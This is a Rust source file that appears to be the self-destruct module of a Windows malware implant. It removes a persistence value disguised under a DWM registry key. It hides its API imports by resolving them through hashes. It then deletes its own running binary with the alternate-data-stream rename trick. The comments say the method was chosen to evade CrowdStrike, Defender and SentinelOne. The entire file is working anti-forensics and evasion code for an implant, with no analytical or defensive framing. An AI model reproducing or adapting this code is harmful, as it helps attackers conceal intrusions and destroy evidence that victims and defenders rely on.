//! Self-destruct — clean up and remove the implant from disk.
//!
//! Uses the ADS (Alternate Data Stream) self-delete technique:
//!   1. Open the running binary with DELETE|SYNCHRONIZE access
//!   2. Rename the default $DATA stream to ":dead" via SetFileInformationByHandle
//!   3. Close the handle (disassociates filename from data)
//!   4. Reopen with DELETE access + FILE_FLAG_DELETE_ON_CLOSE
//!   5. Close — file is deleted immediately
//!
//! This avoids MoveFileExW(MOVEFILE_DELAY_UNTIL_REBOOT) which writes to
//! PendingFileRenameOperations and is a well-known self-delete signature
//! detected by CrowdStrike, Defender, and SentinelOne.

use core::ffi::c_void;
use crate::evasion::api_resolve;

// Module/function hashes — all const so they're computed at compile time
const KERNEL32_HASH: u32 = api_resolve::djb2(b"kernel32.dll");
const GET_MODULE_FILENAME_W_HASH: u32 = api_resolve::djb2(b"GetModuleFileNameW");
const CREATE_FILE_W_HASH: u32 = api_resolve::djb2(b"CreateFileW");
const SET_FILE_INFO_HASH: u32 = api_resolve::djb2(b"SetFileInformationByHandle");
const CLOSE_HANDLE_HASH: u32 = api_resolve::djb2(b"CloseHandle");

// Win32 constants
const DELETE: u32 = 0x0001_0000;
const SYNCHRONIZE: u32 = 0x0010_0000;
const FILE_SHARE_READ: u32 = 0x0000_0001;
const OPEN_EXISTING: u32 = 3;
const FILE_ATTRIBUTE_NORMAL: u32 = 0x80;
const FILE_FLAG_DELETE_ON_CLOSE: u32 = 0x0400_0000;
const FILE_RENAME_INFO: u32 = 3;
const INVALID_HANDLE_VALUE: isize = -1;

/// Execute self-destruct sequence:
/// 1. Remove persistent implant ID from registry
/// 2. Delete the binary via ADS stream rename trick
/// 3. Exit cleanly
pub fn execute() -> ! {
    unsafe {
        clean_registry();

        let kernel32 = api_resolve::get_module_by_hash(KERNEL32_HASH);
        if let Some(k32) = kernel32 {
            if let Some(exe_path) = get_own_path(k32) {
                ads_self_delete(&exe_path, k32);
            }
        }
    }

    std::process::exit(0);
}

unsafe fn clean_registry() {
    use windows_sys::Win32::System::Registry::*;

    let path: Vec<u16> = "Software\\Microsoft\\Windows\\DWM\0"
        .encode_utf16()
        .collect();
    let val_name: Vec<u16> = "Composition\0".encode_utf16().collect();

    let mut key: HKEY = std::ptr::null_mut();
    if RegOpenKeyExW(HKEY_CURRENT_USER, path.as_ptr(), 0, KEY_WRITE, &mut key) == 0 {
        RegDeleteValueW(key, val_name.as_ptr());
        RegCloseKey(key);
    }
}

unsafe fn get_own_path(kernel32: *mut c_void) -> Option<Vec<u16>> {
    let gmfn = api_resolve::get_export_by_hash(kernel32, GET_MODULE_FILENAME_W_HASH)?;

    type GetModuleFileNameFn = unsafe extern "system" fn(*mut c_void, *mut u16, u32) -> u32;
    let get_module_filename: GetModuleFileNameFn = core::mem::transmute(gmfn);

    let mut buf = vec![0u16; 512];
    let len = get_module_filename(std::ptr::null_mut(), buf.as_mut_ptr(), buf.len() as u32);
    if len == 0 || len >= buf.len() as u32 {
        return None;
    }
    buf.truncate(len as usize + 1); // include null terminator
    Some(buf)
}

// Type aliases for PEB-resolved Win32 functions
type CreateFileFn = unsafe extern "system" fn(
    *const u16, u32, u32, *const c_void, u32, u32, *mut c_void,
) -> isize;
type SetFileInfoFn = unsafe extern "system" fn(
    isize, u32, *const c_void, u32,
) -> i32;
type CloseHandleFn = unsafe extern "system" fn(isize) -> i32;

/// ADS self-delete: rename the $DATA stream then reopen with DELETE_ON_CLOSE.
unsafe fn ads_self_delete(exe_path: &[u16], kernel32: *mut c_void) {
    let create_file_w: CreateFileFn = match api_resolve::get_export_by_hash(kernel32, CREATE_FILE_W_HASH) {
        Some(f) => core::mem::transmute(f),
        None => return,
    };
    let set_file_info: SetFileInfoFn = match api_resolve::get_export_by_hash(kernel32, SET_FILE_INFO_HASH) {
        Some(f) => core::mem::transmute(f),
        None => return,
    };
    let close_handle: CloseHandleFn = match api_resolve::get_export_by_hash(kernel32, CLOSE_HANDLE_HASH) {
        Some(f) => core::mem::transmute(f),
        None => return,
    };

    // Step 1: Open the binary with DELETE|SYNCHRONIZE access
    let h = create_file_w(
        exe_path.as_ptr(),
        DELETE | SYNCHRONIZE,
        FILE_SHARE_READ,
        std::ptr::null(),
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        std::ptr::null_mut(),
    );
    if h == INVALID_HANDLE_VALUE {
        return;
    }

    // Step 2: Rename the default $DATA stream to ":dead"
    // FILE_RENAME_INFO layout:
    //   ReplaceIfExists: u32 (BOOLEAN, 4 bytes on MSVC ABI but we use repr(C))
    //   RootDirectory:   HANDLE (8 bytes on x64)
    //   FileNameLength:  u32
    //   FileName:        [u16; N]
    let stream_name: [u16; 5] = [b':' as u16, b'd' as u16, b'e' as u16, b'a' as u16, b'd' as u16];
    let file_name_len_bytes = (stream_name.len() * 2) as u32;

    // Build FILE_RENAME_INFO in a byte buffer to avoid struct layout issues
    // Layout: [ReplaceIfExists: i32(4)] [padding: 4] [RootDirectory: u64(8)] [FileNameLength: u32(4)] [FileName: u16[]]
    let info_size = 4 + 4 + 8 + 4 + (stream_name.len() * 2);
    let mut info_buf = vec![0u8; info_size];

    // ReplaceIfExists = FALSE (0) at offset 0 — already zero
    // RootDirectory = NULL at offset 8 — already zero
    // FileNameLength at offset 16
    let len_bytes = file_name_len_bytes.to_le_bytes();
    info_buf[16] = len_bytes[0];
    info_buf[17] = len_bytes[1];
    info_buf[18] = len_bytes[2];
    info_buf[19] = len_bytes[3];
    // FileName at offset 20
    for (i, &ch) in stream_name.iter().enumerate() {
        let le = ch.to_le_bytes();
        info_buf[20 + i * 2] = le[0];
        info_buf[20 + i * 2 + 1] = le[1];
    }

    let rename_ok = set_file_info(
        h,
        FILE_RENAME_INFO,
        info_buf.as_ptr() as *const c_void,
        info_buf.len() as u32,
    );
    close_handle(h);

    if rename_ok == 0 {
        return;
    }

    // Step 3: Reopen with DELETE access + FILE_FLAG_DELETE_ON_CLOSE
    let h2 = create_file_w(
        exe_path.as_ptr(),
        DELETE,
        0,
        std::ptr::null(),
        OPEN_EXISTING,
        FILE_FLAG_DELETE_ON_CLOSE,
        std::ptr::null_mut(),
    );
    if h2 != INVALID_HANDLE_VALUE {
        // Step 4: Close — file is deleted here
        close_handle(h2);
    }
}
